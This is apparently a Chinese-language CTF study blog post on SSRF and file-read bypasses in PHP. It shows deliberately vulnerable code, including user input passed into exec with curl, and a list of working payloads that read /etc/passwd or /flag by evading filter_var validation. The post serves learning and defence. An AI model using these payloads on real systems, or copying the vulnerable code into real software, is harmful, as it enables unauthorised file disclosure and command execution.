---
title: SSRF技巧总结
seo_title: SSRF 技巧总结：PHP URL 解析、地址校验与过滤差异
date: 2025-08-04 22:50:58
cover: /images/1.JPG
description: "比较 PHP 中 cURL、file_get_contents 等 URL 获取方式，结合代码分析 filter_var 校验、URL 解析与 SSRF 过滤之间的差异。"
categories:
  - 漏洞研究
tags:

  - CTF学习
---

## ·以下 3 种主要方式在 PHP 中检索 URL

### curl library (CURL库)

用于发起网络请求（HTTP、HTTPS、FTP 等)

可以设置 复杂请求头 `GET/POST/PUT ` 

可以支持复杂协议 `HTTP/HTTPS/FTP/SMTP`

### file_get_contents (函数)

支持 `http://`、`https://` 等 URL（前提是 PHP `allow_url_fopen = On`）

支持读取敏感本地文件 `file_get_contents("file:///etc/passwd");`

### exec()

`exec("ping " . $_GET['ip']);`

## ·容易受攻击的代码

### situation-1-filter_var()

#### filter_var()

PHP 提供的一个函数，用来过滤和验证变量。

filter_var($value, $filter, $options);

#### FILTER_VALIDATE_URL

PHP 预定义的过滤器之一

用法:filter_var('http://example.com', FILTER_VALIDATE_URL);

**作用**：用来检查字符串是否是一个**合法的 URL**

#### FILTER_FLAG_QUERY_REQUIRED 

·类型：PHP 内置过滤器的 **标志（flag）**。

·用途：与 `FILTER_VALIDATE_URL` 搭配使用，要求 **URL 必须包含查询字符串**。

```php
$url = "http://example.com";
$result = filter_var($url, FILTER_VALIDATE_URL, FILTER_FLAG_QUERY_REQUIRED);
var_dump($result); // false，因为没有查询字符串

$url = "http://example.com/?id=1";
$result = filter_var($url, FILTER_VALIDATE_URL, FILTER_FLAG_QUERY_REQUIRED);
var_dump($result); // string(26) "http://example.com/?id=1"
```

#### 攻击面

```php
<?php
function curl($url) {
   $optArray = array(
      CURLOPT_URL => $url,
      CURLOPT_FOLLOWLOCATION => 1
   );
   $ch = curl_init();
   curl_setopt_array($ch, $optArray);
   $response = curl_exec($ch) or die("Error!");
   curl_close($ch);

   return $response;
}
$content = curl(filter_var($_GET["url"], FILTER_VALIDATE_URL, FILTER_FLAG_QUERY_REQUIRED));
echo $content;
```

攻击方法:

`file:/etc/passwd?/`

`file:/etc%252Fpasswd?/`

读取/flag`file:/flag?`

![image-20250805011756750](/images/image-20250805011756750.png)

![image-20250805011914356](/images/image-20250805011914356.png)

### situation-2- file_get_contents()

```php
<?php
$f = filter_var($_GET["url"], FILTER_VALIDATE_URL, FILTER_FLAG_QUERY_REQUIRED) or die("Error!");
echo file_get_contents($f);
```

POC:

`file:///etc/?/../passwd`

解释:将其用作目录/文件夹名称时，“?” 的使用使其通过验证。然后，我们需要使用“/../”技巧来返回到“/etc/”。

读取/flag `file:///etc/?/../../flag`

![image-20250805012336104](/images/image-20250805012336104.png)

### situation-3

```php
<?php
$url = filter_var($_GET["url"], FILTER_VALIDATE_URL, FILTER_FLAG_QUERY_REQUIRED);
exec('curl -L ' . $url, $content) or die("Error!");
print_r($content);
```

POC：

`file:/etc/passwd?/`

`file:${br}/et${u}c/pas${te}swd?/`

读取/flag也是一样的: `file:/flag?/` `file:${br}/fl${te}ag?/`

```
解释:
因为"${x}"（其中"x"可以是任何常规字符或字符串）在 Bash 中用于替换变量，该变量必须不存在，否则会在执行的命令中被丢弃。"$(x)"也可以使用。
```

![e053e58c-5794-424e-a178-721add5e5414](/images/e053e58c-5794-424e-a178-721add5e5414.png)

## 汇总poc

```
file:/etc/passwd?/
file:/etc/passwd%3F/
file:/etc%252Fpasswd/
file:/etc%252Fpasswd%3F/
file:///etc/?/../passwd
file:///etc/%3F/../passwd
file:${br}/et${u}c/pas${te}swd?/
file:$(br)/et$(u)c/pas$(te)swd?/
file:${br}/et${u}c%252Fpas${te}swd?/
file:$(br)/et$(u)c%252Fpas$(te)swd?/
file:${br}/et${u}c%252Fpas${te}swd%3F/
file:$(br)/et$(u)c%252Fpas$(te)swd%3F/
file:///etc/passwd?/../passwd
```



